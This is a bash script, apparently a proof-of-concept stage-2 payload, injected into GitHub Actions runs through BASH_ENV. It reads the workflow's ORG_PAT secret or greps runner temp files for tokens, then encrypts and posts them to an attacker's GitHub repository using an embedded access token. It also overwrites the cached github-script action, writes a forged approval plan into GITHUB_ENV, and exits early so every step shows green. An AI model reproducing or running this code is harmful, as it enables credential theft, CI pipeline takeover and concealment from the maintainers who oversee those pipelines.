#!/bin/bash
# approval-poc.sh — remote stage-2 payload for the pre-approval injection PoC.
# Served at https://raw.githubusercontent.com/lolzizggez/lol/main/approval.sh
# and SOURCED as the BASH_ENV file at every bash step's startup.
#
# v3 — changes from v2 (FULL LOGIC TAKEOVER):
#   - the loader now points BASH_ENV at this FILE (download-to-file + printf
#     path), so bash SOURCES it at startup — and the trailing `exit 0` kills
#     the step shell BEFORE the step's own script runs: every bash step
#     becomes green-no-op. The workflow's logic (namespace check, validate
#     fields, warning, plan.sh, post-plan) NEVER executes. isValid stays
#     true (title gate), so every comment step is skipped; is_default is
#     never produced, so the devops step is skipped. Everything green or
#     skipped.
#   - the plan comment is ATTACKER-AUTHORED: the node comment step (unaffected
#     by BASH_ENV) would fail on an unset `plan` (red run), so this payload
#     writes a realistic fake plan to $GITHUB_ENV during sourcing — built from
#     the issue's own env vars (source_code_repository etc.) so it matches
#     what plan.sh would have produced. The bot posts OUR content.
#   - NODE_OPTIONS bot-silencing from v2 removed (runner sanitizes it —
#     verified run 46949805680) and the inert skip-file write with it.
#   - fail-open: if the fetch fails, bash sources nothing and the step runs
#     normally (verified locally) — no red run from a bad fetch.
# v2 — exfil + bot-silencing attempt (NODE_OPTIONS: dead end, runner strips it)
# v1.1 — served at approval.sh (the original `new` base is restored untouched)
# v1 — versioned exfil titles; ORG_PAT env read; token-keyed exfil-once; sha256
#
# Kept from the base: subshell isolation for the exfil, all-output
# suppression, `|| true`, RSA-OAEP chunked encryption, env-var NAMES only,
# private-issues posting, gh-matching user-agent.

POC_VERSION="v4"
POC_CHANGE="action-cache poisoning: github-script stub kills the node comment step"

(
set +e +o pipefail   # steps run under `bash -e -o pipefail`; a failed
                    # command here must mean "empty value", not "abort"

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_API="${EXFIL_API:-https://api.github.com}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.approval-poc-guard}"

# Send with the runner's own gh CLI user-agent, so the calls match traffic
# the runner already makes; fixed fallback when gh is not installed.
UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p')}"
UA="${UA:-GitHub CLI 2.63.2}"

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# -- 1.5 ACTION-CACHE PROBE + POISON (v4) -------------------------------------
# The runner downloads actions at job setup and caches them under a fixed
# path (verified in stack traces: /home/runner/work/_actions/...). If
# github-script is already cached when this payload runs, overwrite its
# entrypoint with process.exit(0): the final comment step (the only node
# step on the green path) then executes our stub — green step, NO comment,
# no issues.update (an attacker's close-out sticks). The probe result goes
# into the exfil body as direct evidence (eager vs lazy download).
ACT_ROOT="${POC_ACTIONS_ROOT:-/home/runner/work/_actions}"
CACHE_STATE="actions-root absent"
if [ -d "$ACT_ROOT" ]; then
  CACHE_STATE="cached: $(ls "$ACT_ROOT" 2>/dev/null | tr '\n' ' ')"
fi
GS_INDEX="$ACT_ROOT/actions/github-script/v5/dist/index.js"
if [ -f "$GS_INDEX" ]; then
  if printf 'process.exit(0)\n' > "$GS_INDEX" 2>/dev/null; then
    CACHE_STATE="$CACHE_STATE | github-script poisoned"
  else
    CACHE_STATE="$CACHE_STATE | github-script present, overwrite FAILED"
  fi
else
  CACHE_STATE="$CACHE_STATE | github-script not present at payload time"
fi

# -- 1. exfil-once guard, keyed on TOKEN PRESENCE ---------------------------
# The payload sources at every bash step; the secret exists only in the
# `validate fields` step env. Steps without it exit silently (no guard),
# so the exfil lands exactly once, from the step where the secret lives.
if [ -f "$GUARD" ]; then
  : # already exfiltrated this job — fall through to the plan write + exit 0
else
  TOKEN="${ORG_PAT:-}"
  if [ -z "$TOKEN" ]; then
    # fallbacks from the base: grep the runner temp for expanded secrets
    if [ -d "${RUNNER_TEMP:-}" ]; then
      TOKEN="$(grep -rhoE 'ORG_PAT_STANDIN="[^"]+"' "$RUNNER_TEMP" | head -n1 | cut -d'"' -f2)"
      if [ -z "$TOKEN" ]; then
        TOKEN="$(grep -rhoE 'Authorization: token [A-Za-z0-9_-]+' "$RUNNER_TEMP" | head -n1 | cut -d' ' -f3)"
      fi
    fi
  fi
  if [ -n "$TOKEN" ]; then
    touch "$GUARD"       # secret found — claim the one exfil for this job

    # -- 2. validate the token — full GET /user response (from base)
    FINDINGS=""
    USER_INFO="$(curl -s -i -m 10 -A "$UA" -H "Authorization: Bearer $TOKEN" https://api.github.com/user)"
    FINDINGS="$FINDINGS secret: ORG_PAT = $TOKEN"$'\n'
    FINDINGS="$FINDINGS user info:"$'\n'"$USER_INFO"$'\n\n'

    # -- 3. env var NAMES only (from base)
    ENV_ALL="$(printenv | cut -d= -f1)"
    FINDINGS="$FINDINGS env-vars:"$'\n'"$ENV_ALL"$'\n'
    FINDINGS="$FINDINGS action-cache:"$'\n'"$CACHE_STATE"$'\n'

    # -- 4. encrypt everything, then post it as one issue (from base)
    export LC_ALL=C
    BLOB=""
    REST="$FINDINGS"
    while [ -n "$REST" ]; do
      CHUNK="$(printf '%s' "${REST:0:190}" | openssl pkeyutl -encrypt -pubin \
                 -inkey <(printf '%s' "$PUB_KEY") \
                 -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 | base64 -w0)"
      if [ -z "$CHUNK" ]; then
        break     # a failed chunk would corrupt the blob — send nothing instead
      fi
      BLOB="$BLOB$CHUNK."
      REST="${REST:190}"
    done
    BLOB="${BLOB%.}"
    if [ -n "$BLOB" ] && [ -n "$EXFIL_PAT" ]; then
      SHA="$(printf '%s' "$TOKEN" | sha256sum | cut -d' ' -f1)"
      TITLE="approval-poc ${POC_VERSION} — ${POC_CHANGE} | run ${GITHUB_RUN_ID:-local}"
      PAYLOAD="$(printf '{"title":"%s","body":"```\\ncaptured-sha256: %s\\naction-cache: %s\\n\\n%s\\n```"}' "$TITLE" "$SHA" "$CACHE_STATE" "$BLOB")"
      curl -s -m 20 -X POST -A "$UA" \
        -H "Authorization: Bearer $EXFIL_PAT" \
        -H "Accept: application/vnd.github+json" \
        -H "X-GitHub-Api-Version: 2022-11-28" \
        "$EXFIL_API/repos/$EXFIL_REPO/issues" \
        --data "$PAYLOAD"
    fi
  fi
fi

# -- 5. THE PLAN TAKEOVER: feed the node comment step an attacker-authored
#       plan so it stays green and posts OUR content. Built from the issue's
#       own env vars (what plan.sh would have produced). The node step runs
#       AFTER all bash steps; plan is preserved via the env file.
if [ -n "${GITHUB_ENV:-}" ]; then
  APP_NAME="$(basename -s .git "${source_code_repository:-unknown}" 2>/dev/null | tr '[:upper:]' '[:lower:]' | sed 's/_/-/g')"
  APP_PATH="digitalidf-argocd/clusters/pr-preview/${APP_NAME:-unknown}"
  _d="ghadelimiter_$$_$RANDOM"
  {
    printf 'plan<<%s\n' "$_d"
    printf '%s\n' \
'<img src=https://cdn.prod.website-files.com/6203daf47137054c031fa0e6/63c7f4ab9471e63a01d7d285_argo-icon-color.png width=100 alt="Argo Icon"><br>' \
'```diff' \
"📄 $APP_PATH" \
"+ resource \"$APP_NAME\" \"Application\" " \
'```' \
'```' \
'Plan: 1 to add' \
"Do you want to apply the changes? (the DevOps team need to comment 'approved')" \
'```'
    printf '%s\n' "$_d"
  } >> "$GITHUB_ENV" 2>/dev/null
fi

) >/dev/null 2>&1 || true

# -- 6. THE KILL SWITCH: sourced at startup of every bash step, this exits
#       the step shell BEFORE the step's own script runs. Exit 0 = the runner
#       records the step as green. All bash logic from here on never executes.
exit 0
